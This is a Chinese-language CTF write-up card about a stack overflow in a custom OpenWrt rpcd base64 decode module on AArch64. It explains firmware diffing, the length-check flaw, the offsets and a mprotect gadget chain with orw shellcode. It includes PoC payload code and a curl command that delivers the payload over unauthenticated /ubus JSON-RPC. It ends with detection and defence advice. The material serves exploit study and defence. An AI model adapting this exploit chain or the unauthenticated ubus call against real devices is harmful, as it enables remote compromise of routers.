---
id: ctf-pwn-aarch64-openwrt-ubus-base64-decode-stack-overflow
title: AArch64 OpenWrt ubus base64 decode 栈溢出：固件 diff 定位新增 rpcd 模块，mprotect gadget 链 + orw shellcode 远程 getshell
type: scenario
domain: ctf
path: ctf/pwn
technique: aarch64-openwrt-ubus-base64-decode-stack-overflow
aliases:
- d3op
- OpenWrt ubus 漏洞
- base64 decode 栈溢出
- AArch64 mprotect gadget
- 固件 diff 找攻击面
- ubus 未授权调用
tags:
- pwn
- aarch64
- openwrt
- ubus
- base64
- stack-overflow
- rop
- mprotect
- shellcode
- firmware
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V725
  verified_at: '2026-11-14T03:48:24+08:00'
  notes: '已对照原文全文（无图片）核对：OpenWrt 22.03.3 r20028-43d71ad93e 固件 diff（新增 /usr/libexec/rpcd/base64、unauthenticated.json 开放 base64 decode/encode、network、shadow、/flag）；decode 源码 size%4==0、len=3*(size>>2) 减两个等号、v16[1028] 无边界检查；保护 Partial RELRO/无 canary/NX/No PIE；PoC 偏移 0x418 起四个局部变量控制值、0x430 覆盖 x30、magic gadget 0x4579A4（MOV W2,#7 + 从 [X0+0x490/0x498/0x4A0] 载参 BL sub_423340）、orw shellcode、{"output": " 前缀布局、全零 sid 的 /ubus JSON-RPC 远程调用，均与卡一致。修正：将「v24=0x7777」按反汇编布局改为 size=0x7777/v23=0x41d/v24=0x584/len=0x777 四个控制值。dedup 除自身外全为 new（aarch64 ret2csu/mprotect/orw 等通用卡），非同一链。CTF 题无受影响版本，不设 versions；PoC 未本机复跑。'
---

## 一句话结论

CTF 固件题给出现成 OpenWrt rootfs 时，先用同版本官方固件做 diff：新增文件与 ACL 变化即攻击面（本题新增 `/usr/libexec/rpcd/base64` 且 `unauthenticated.json` 给未认证会话开放 base64 encode/decode）；该 rpcd 模块的 decode 在计算输出长度时只按输入长度取整并处理两个 `=`，解码循环写入 1028 字节栈缓冲区时不检查索引边界，形成栈溢出；AArch64 下用 mprotect 调用点 gadget（从可控结构体加载 x0/x1/x2=7）把数据段/栈内存改成 RWX，跳 orw shellcode 读 /flag，最后通过 `/ubus` JSON-RPC 未认证调用提交 base64 编码的 payload 远程拿 flag。

## 原理

- **固件 diff 定位攻击面**：题目 hint 提示与官方 rootfs 对比；同版本（OpenWrt 22.03.3）diff 显示新增 `/etc/config/network`、`/etc/shadow` 中 root 密码哈希、根目录 `/flag`、`/usr/libexec/rpcd/base64`，以及 `usr/share/rpcd/acl.d/unauthenticated.json` 新增 `base64: [decode, encode]` 权限——说明存在一个未认证可调用的 ubus base64 服务，漏洞点大概率在此。
- **ubus 是 OpenWrt 的 RPC 总线**：`ubus list` 列出对象，`ubus -v list base64` 得到方法签名 `encode/decode {"input":"String"}`；rpcd 以 ubus 对象形式实现，HTTP 侧可由 ubusd/nginx 的 `/ubus` JSON-RPC 转发（`{"jsonrpc":"2.0","method":"call","params":[<sid>,"base64","decode",{"input":"..."}]}`），ACL 决定未认证会话能调用哪些对象方法。
- **decode 的长度计算缺陷**：`size = 输入长度`，要求 `size % 4 == 0`；`len = 3*(size/4)`，若倒数第一/第二字符为 `=` 则各减 1。解码循环按 4 字符一组写 `v16[v23++]`（v16 为栈上 1028 字节缓冲），只以 `len > v23` 判断是否写，而 `len` 可达 3*(size/4)（输入长度受 read_input 0xFFF 限制），远超 1028，于是越界写栈。
- **为什么要精确控制相邻局部变量**：v16 之后紧跟 v17..v21、size、v23（写索引）、v24（读索引）、len 等局部变量，溢出会覆盖它们；其中 v24 是输入读指针，被覆盖后下一次 `json_input[v24]` 会越界读导致 SIGSEGV——必须先让覆盖值满足循环/判断逻辑（原文在偏移 0x418 后依次写入 size=0x7777、v23=0x41d、v24=0x584、len=0x777 四个控制值）才能稳定走到返回地址。
- **AArch64 利用**：检查保护为 Partial RELRO / 无 canary / NX / No PIE（0x400000 基址），可直接覆盖 x30 返回地址；因二进制无 system，改用 mprotect `sub_423340(addr,size,prot)`：寻找「从 x19/x0 指向结构体偏移加载 x1/x0、x2 由调用点 MOV W2,#7 固定、随后 BL mprotect」的调用点作为 magic gadget，配合 `ldr x0,[sp,#0x20]` 等栈 gadget 布置参数，把可写段改成 RWX 后 ret 到 shellcode。
- **shellcode 与远程输出适配**：shellcode 用 open/read/write（orw）读 `/flag`；本地直接输出即可，远程 ubus 响应格式是 `{"output": "%s"}`，若 shellcode 把 flag 写在任意地址，响应里不会包含——因此在 payload 内存布局中预置 `{"output": "` 前缀、让 shellcode 把 flag 写到其后，再在同一地址区放置结尾的 `"}`，使 ubus 回显直接返回 JSON 内的 flag。
- **远程投递**：`curl -d '{"jsonrpc":"2.0","id":null,"method":"call","params":["00000000000000000000000000000000","base64","decode",{"input":"<b64>"}]}' http://host/ubus`，会话 id 用全零字符串即命中 unauthenticated ACL。

## 触发条件

- 目标为 OpenWrt 类固件且 rpcd 的 base64 模块暴露给未认证 ubus 会话（ACL 配置错误或题目故意放开）。
- 攻击者可访问 `/ubus` HTTP RPC 或本地 ubus socket，能提交 `decode` 的 input。
- 二进制为 AArch64 且缺少 canary/PIE（本题保护组合），或存在其他可绕过的保护。
- 输入长度上限（read_input 0xFFF）足够长，可覆盖返回地址。

## 利用步骤

1. 解包固件（squashfs），与官方同版本 rootfs 做 `diff -aur`，列出新增文件、diff 的 shadow/ACL；重点看 rpcd 模块与 `acl.d`。
2. 在目标/模拟环境 `ubus list`、`ubus -v list base64`，`ubus call base64 encode '{"input":"x"}'` 验证接口。
3. 逆向 rpcd base64 的 decode：确认长度计算、`=` 处理、输出缓冲与循环边界，定位溢出偏移（v16 到返回地址，本题 0x418 后先控制相邻变量再覆盖 x30）。
4. 检查保护（checksec）：无 canary、No PIE 时直接覆盖返回地址；找 mprotect 调用点 gadget 与栈加载 gadget，构造 mprotect(可写段, size, 7) + 跳 shellcode 的链。
5. 本地用 `{"input":"<b64_encoded_payload>"}` 调 `./base64 call decode` 调试跑通 orw 读 flag。
6. 远程把 payload base64 编码后经 `/ubus` JSON-RPC 提交；按响应格式构造 `{"output": "` 前缀与 flag 输出地址，确认回显 flag。

## PoC

```python
# 关键结构示意（本地）
p1  = shellcode                                   # orw: open("/flag"), read, write
p1  = p1.ljust(0x200, b'a')
p1 += p64(0) + p64(0x4A3000) + p64(0x4A0000)      # 供 magic gadget 加载的结构体值
p1  = p1.ljust(0x300, b'a'); p1 += b'{"output": "'
p1  = p1.ljust(0x350, b'a'); p1 += b'"}'
p1  = p1.ljust(0x418, b'a')                       # 精确填充到相邻局部变量区
p1 += b'\x77\x77\x00\x00' + b'\x1d\x04\x00\x00' + b'\x84\x05\x00\x00' + b'\x77\x07\x00\x00'
p1 += p64(0)                                      # 之后接 gadget 链覆盖 x30
# gadget: ldr x0,[sp,#0x20]; ... ret  +  magic gadget(0x4579A4)
#         MOV W2,#7; LDR X3,[X0,#0x490]; LDR X1,[X0,#0x498]; LDR X0,[X0,#0x4A0]; ... BL mprotect
```

```bash
# 远程未认证 ubus 调用（sid 全零命中 unauthenticated ACL）
curl -d '{"jsonrpc":"2.0","id":null,"method":"call","params":["00000000000000000000000000000000","base64","decode",{"input":"<BASE64_PAYLOAD>"}]}' http://host/ubus
# 响应: {"jsonrpc":"2.0","id":null,"result":[0,{"output":"flag{...}"}]}
```

说明：原文在本地与远程实测拿到 flag；PoC 未在本机执行，偏移与 gadget 地址仅对本题二进制有效。

## 变体与关联

- 关联：AArch64 ret2csu + mprotect + shellcode 的通用思路见 [[binary-pwn-rop-aarch64-ret2csu-mprotect-shellcode]]；AArch64 ret2csu 寄存器映射见 [[binary-pwn-rop-aarch64-ret2csu-register-mapping-ret2libc]]；mprotect+orw 的 x86 同类见 [[ctf-pwn-offbyone-tcache-stdout-leak-mprotect-orw-sandbox]]。
- 关联：OpenWrt squashfs 解包与 overlay 分析见 [[code-analysis-reverse-firmware-openwrt-squashfs-jffs2-overlay]]；固件 diff 定位新增服务是本题最可复用的侦察步骤。
- 变体：若目标有 canary/PIE，需要先泄露再改写；若 ubus 仅本地 socket 可达，需先获得命令执行/端口转发；rpcd 其他模块（file、network）同样可成为未授权攻击面。
- 边界：ACL 未放开、输入长度受限、二进制保护齐全、无法访问 ubus 接口时链不成立。

## 检测与防御

- 检测：对固件做基线 diff（与官方同版本对比新增文件、ACL、rpcd 模块）；监控 `/ubus` JSON-RPC 中 method=base64/decode 的异常大 input；ubus 调用日志与 rpcd ACL 审计。
- 防御：rpcd ACL 最小权限（不要向 unauthenticated 开放编解码等处理模块）；decode 输出按真实剩余长度或先分配足够缓冲并严格检查索引；编译开启 stack canary/PIE；固件发布前做与上游的差异审计。
